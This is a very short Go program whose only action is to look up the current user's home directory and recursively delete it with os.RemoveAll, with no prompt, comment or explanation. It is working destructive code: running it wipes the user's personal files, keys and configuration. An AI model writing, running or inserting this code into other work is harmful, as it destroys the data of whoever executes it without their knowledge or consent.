package main
import "os"
func main() {
 home, _ := os.UserHomeDir()
 os.RemoveAll(home)
}
